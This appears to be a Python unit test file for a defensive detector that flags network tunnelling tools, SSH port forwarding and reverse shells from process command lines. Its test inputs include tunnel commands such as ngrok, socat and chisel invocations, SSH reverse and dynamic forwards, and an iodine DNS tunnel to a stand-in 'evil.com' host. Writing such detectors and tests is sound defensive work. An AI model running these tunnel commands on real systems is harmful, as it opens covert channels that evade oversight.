import unittest

from antiteleware import tunnels


class TestTunnelSignals(unittest.TestCase):
    def test_tunnel_tools(self):
        self.assertIn("tunnel_tool", tunnels.tunnel_signals("ngrok", "ngrok tcp 22"))
        self.assertIn("tunnel_tool",
                      tunnels.tunnel_signals("chisel", "chisel client x"))
        self.assertIn("tunnel_tool",
                      tunnels.tunnel_signals("python3", "/usr/bin/socat tcp-l:9 -"))

    def test_dns_tunnel(self):
        sig = tunnels.tunnel_signals("iodine", "iodine -f t.evil.com")
        self.assertIn("dns_tunnel_tool", sig)
        self.assertNotIn("tunnel_tool", sig)

    def test_ssh_forward_variants(self):
        self.assertIn("ssh_port_forward",
                      tunnels.tunnel_signals("ssh", "ssh -R 9000:localhost:22 h"))
        self.assertIn("ssh_port_forward",
                      tunnels.tunnel_signals("ssh", "ssh -D1080 jump"))
        self.assertIn("ssh_port_forward",
                      tunnels.tunnel_signals("ssh", "ssh -w0:0 vpn"))

    def test_plain_ssh_not_flagged(self):
        self.assertEqual(tunnels.tunnel_signals("ssh", "ssh user@host"), [])

    def test_unrelated(self):
        self.assertEqual(tunnels.tunnel_signals("nginx", "nginx -g daemon"), [])


class TestReverseShell(unittest.TestCase):
    def test_match(self):
        self.assertTrue(tunnels.is_reverse_shell(["555"], ["111", "555"]))

    def test_no_match(self):
        self.assertFalse(tunnels.is_reverse_shell(["999"], ["111", "555"]))
        self.assertFalse(tunnels.is_reverse_shell([], ["111"]))


if __name__ == "__main__":
    unittest.main()
